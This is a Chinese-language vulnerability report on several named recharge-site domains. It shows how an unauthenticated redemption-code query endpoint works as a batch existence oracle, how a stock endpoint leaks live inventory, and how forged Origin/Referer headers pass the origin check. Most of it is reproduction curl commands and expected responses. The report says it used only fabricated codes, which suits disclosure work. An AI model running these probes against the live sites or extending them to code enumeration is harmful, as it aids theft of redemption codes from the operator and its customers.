# /api/card-recharge/query 零鉴权批量兑换凭证存在性 oracle + /stock 实时库存泄露

## 一句话结论

零 Cookie / 零 Authorization / 零验证码下，`POST /api/card-recharge/query` 接受换行分隔的多枚兑换凭证（前端自述上限 200 条/次），逐条返回 `status` 并给出六项计数 `summary`。格式门为 `(bbc|bbg|bbt)` + 8 位字母数字 + UUID 4-4-4-12：

- 格式错 → `status=invalid`、`message=兑换凭证格式不正确`（195~228B）
- 格式合法但库中不存在 → `status=not_found`、`message=未找到该兑换凭证`（230B）

两态在 status/message/字节数上稳定分叉，且批量时 summary 计数逐条对齐 ⇒ 服务端真实查库，构成零鉴权批量存在性 oracle。同族 `GET /api/card-recharge/stock` 零鉴权返回实时库存 `available/total`，响应头 `cache-control: private, no-store` + `cf-cache-status: DYNAMIC` 证明是回源实时产物而非边缘缓存。

## 前置条件

1. 目标公网可达；零账号、零 Cookie、零 Authorization、零验证码。
2. 必须带 `Origin: https://<host>` + `Referer: https://<host>/chong`（软同源校验：只比对客户端可伪造的请求头；缺则 403/57B `{"error":"请求来源异常，请刷新页面后重试"}`，仅带 Referer 也放行，Origin/Referer 换成外域则 403）。
3. `curl --noproxy '*'` 直连。走记录/企业代理会改写响应或 TLS 中断，是本类目标最常见假阴性来源。
4. 只投自造的、格式合法但不存在的凭证；不提交真实或疑似真实 CDK，不调 `/redeem` 写面，不做 CDK 空间随机/字典枚举。

## 复现步骤

### 0) 格式门两态（oracle 成立的第一判据）

```bash
H='https://<host>'; J='Content-Type: application/json'
# 格式错：任意不满足格式的串
curl -sS --noproxy '*' -i -X POST "$H/api/card-recharge/query" -H "$J" \
  -H "Origin: $H" -H "Referer: $H/chong" \
  --data '{"cdks":"ABC"}'
# 期望 200 / 195B
# {"results":[{"cdk":"ABC","info":null,"message":"兑换凭证格式不正确","status":"invalid"}],
#  "success":true,"summary":{"errors":0,"exists":0,"invalid":1,"missing":0,"total":1,"unused":0,"used":0}}

# 格式合法但不存在
curl -sS --noproxy '*' -i -X POST "$H/api/card-recharge/query" -H "$J" \
  -H "Origin: $H" -H "Referer: $H/chong" \
  --data '{"cdks":"bbc12345678-1234-1234-1234-123456789012"}'
# 期望 200 / 230B
# {"results":[{"cdk":"bbc12345678-...","info":null,"message":"未找到该兑换凭证","status":"not_found"}],
#  "success":true,"summary":{"errors":0,"exists":0,"invalid":0,"missing":1,"total":1,"unused":0,"used":0}}
```

格式门：前缀 `bbc` / `bbg` / `bbt` 之一 + 8 位字母数字 + `-` + UUID（8-4-4-4-12）。
`invalid` 是服务端格式正则拒绝（未查库）；`not_found` 是格式合法后真实查库无记录——两态可分是 oracle 成立的关键。

### 1) 批量放大（单请求多码）

```bash
curl -sS --noproxy '*' -i -X POST "$H/api/card-recharge/query" -H "$J" \
  -H "Origin: $H" -H "Referer: $H/chong" \
  --data '{"cdks":"bbc10000000-1234-1234-1234-123456789012\nbbc10000001-1234-1234-1234-123456789012\nbbc10000002-1234-1234-1234-123456789012\nbbc10000003-1234-1234-1234-123456789012\nbbc10000004-1234-1234-1234-123456789012\nbbc10000005-1234-1234-1234-123456789012\nbbc10000006-1234-1234-1234-123456789012\nbbc10000007-1234-1234-1234-123456789012\nbbc10000008-1234-1234-1234-123456789012\nbbc10000009-1234-1234-1234-123456789012"}'
# 期望 200 / 1258B，results 逐条 10 项独立 status=not_found
# summary={"errors":0,"exists":0,"invalid":0,"missing":10,"total":10,"unused":0,"used":0}
```

判据：单请求多卡、逐条独立判定、整体始终 200 不整批拒绝；`summary.total == 投递条数`，各项计数与逐条结果严格对齐。前端 placeholder 自述「每行一个 CDK，支持单条或批量（最多 200 条）」。

### 2) 实时库存泄露

```bash
curl -sS --noproxy '*' -i "$H/api/card-recharge/stock" \
  -H "Origin: $H" -H "Referer: $H/chong"
# 期望 200 / 64B
# {"count":"12","data":{"available":12,"total":12},"success":true}
```

判据：重复采样响应体 md5 恒为同一值（本例 b210362230088abe499eb55c1568bd50），响应头 `cache-control: private, no-store, max-age=0` + `cf-cache-status: DYNAMIC` ⇒ 回源 handler 实时产物，不是边缘缓存。

### 3) 第二独立 oracle（同族 CDKEY 校验面）

```bash
curl -sS --noproxy '*' -X POST "$H/api/gpt-<子系统>/verify" -H "$J" \
  -H "Origin: $H" -H "Referer: $H/chong" \
  --data '{"app":"chatgpt","code":"AAAA-BBBBB"}'
# 期望 200 / 135B
# {"data":{"status_code":"cdk.not_found","status_hint":"CDKEY 不存在"},
#  "msg":"CDKEY 不存在","success":false,"code":"cdk.not_found"}
```

注意：该族格式门与 card-recharge **不同**——投 `bbc-UUID` 会被判 400/33B `{"error":"兑换凭证格式不正确"}`，投 `AAAA-BBBBB` 才进业务层 ⇒ 两族格式体系互不通用，oracle 覆盖面互补。`app` 取 chatgpt / claude / grok 返回同一结构；`/api/gpt-<子系统>/query` 同法亦返回 200/135B 同体。

### 4) 双域同后端验证（放大判据）

同一后端往往有多个站点域名。用各自域名的同源 Origin/Referer 请求同一路径：

- `stock` 两次响应应逐字节一致（同 md5）；
- `query` 与 `verify` 结构与结果同形。

若 md5 一致 ⇒ 同一套库存与凭证库，漏洞面按域名数量放大。

## 同 deployment 租户扩展：chong.bei-bei.shop（finding 2512，2026-11-12）

同一 deployment（`dpl_20261109T120620971Z_bfccc83401d37cce`）下的第 4 个租户入口 `https://chong.bei-bei.shop`（canonical=`https://beibeichongzhi.com`）与 beibeichongzhi.com / bei-bei.shop / hwaitool.net 共用同一后端与同一库存数据源，上述 oracle 在该租户上逐条成立：

- 指纹：`GET /` → 200 / 21861B，`<html data-dpl-id="dpl_20261109T120620971Z_bfccc83401d37cce" lang="zh-CN">`，`<title>自助会员充值</title>`，`<link rel="canonical" href="https://beibeichongzhi.com"/>`，`robots=noindex,nofollow,nocache`。
- 批量查询：`POST /api/card-recharge/query`，body `{"cdks":["bbtdeadbeef-1234-4abc-8def-123456789012"]}`，带 `Origin: https://chong.bei-bei.shop` + `Referer: https://chong.bei-bei.shop/` → 200 / 230B，`status=not_found`、`message=未找到该兑换凭证`，六项 `summary` 齐全。
- 库存：`GET /api/card-recharge/stock` 仅带 Origin（或仅 Referer）→ 200 / 64B `{"count":"10","data":{"available":10,"total":10},"success":true}`；同一请求在 hwaitool.net / bei-bei.shop / chong.bei-bei.shop 三域返回 64B 逐字节相同 ⇒ 同一后端、同一库存源。
- 软同源四格：无 Origin/Referer → 403/57B；本域 Origin+Referer → 400/30B「请先填写兑换凭证」（已过门）；Origin=`https://hwaitool.net` → 403/57B（白名单按 host 逐域，不跨域共享）；Origin=`https://evil.example` → 403/57B。
- invoice 同构：`POST /api/card-recharge/invoice {"cdk":"<自造码>"}` → 404/74B `{"code":"CDK_NOT_FOUND","error":"CDK 不存在","message":"CDK 不存在"}`。
- 租户边界：`/login`、`/admin/agents`、`/admin/orders`、`/agent/login`、`/api/health`、`/api/v1/public/products` 等 11 条路径全部 307 → `https://chong.bei-bei.shop/`（27B 纯文本、无 content-type、无 Set-Cookie）；`/lucky-draw` 404/9B「Not found」⇒ chong 是挂载最窄的租户，除兑换面外无独立登录页/后台/抽奖面。
- 边界：只投自造不存在码（`bbtdeadbeef-...`），未使用任何真实兑换凭证、未 redeem/核销/写库。

## 判据链（缺一不可）

1. `invalid` 与 `not_found` 在 status/message/字节数稳定分叉；
2. 批量请求 `summary.total == 投递条数`，`missing`/`invalid` 逐条对齐；
3. 零 Cookie / 零 Authorization 可调用；
4. `/stock` 重复采样恒同 + `private,no-store`/`DYNAMIC` 响应头。

## 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 403/57B「请求来源异常」 | 缺 Origin/Referer，或值不是目标自身域 |
| 所有码都 invalid | 不满足 `(bbc\|bbg\|bbt)+8位字母数字+UUID` 格式 |
| 单请求多条只判第一条 | 分隔符不是换行 `\n`（不要用逗号） |
| 404 HTML | 路径随构建变化，从 `/chong` 页面 chunk 现取 |
| 000 / TLS EOF | 走了代理，改 `--noproxy '*'` |
| 429 | 请求过密，串行间隔 ≥2s |

## 影响边界（不超卖）

- 已证实：零凭据可调、单请求批量、逐条判定、实时库存可读、软同源可绕、双域/多租户同后端。
- 未证实：`exists/unused/used` 命中态（本轮只投自造不存在码，恒为 0）；未提交任何真实或疑似真实兑换凭证；未调 `/redeem` 写面；未做 CDK 空间随机/字典枚举；未触发下发。
- 结论定位：**零鉴权批量存在性 oracle + 实时库存泄露**，不是已证实的凭证盗用或资金损失。要升级成资金链结论，必须另证「用真实有效 CDK 走通兑换并到账」。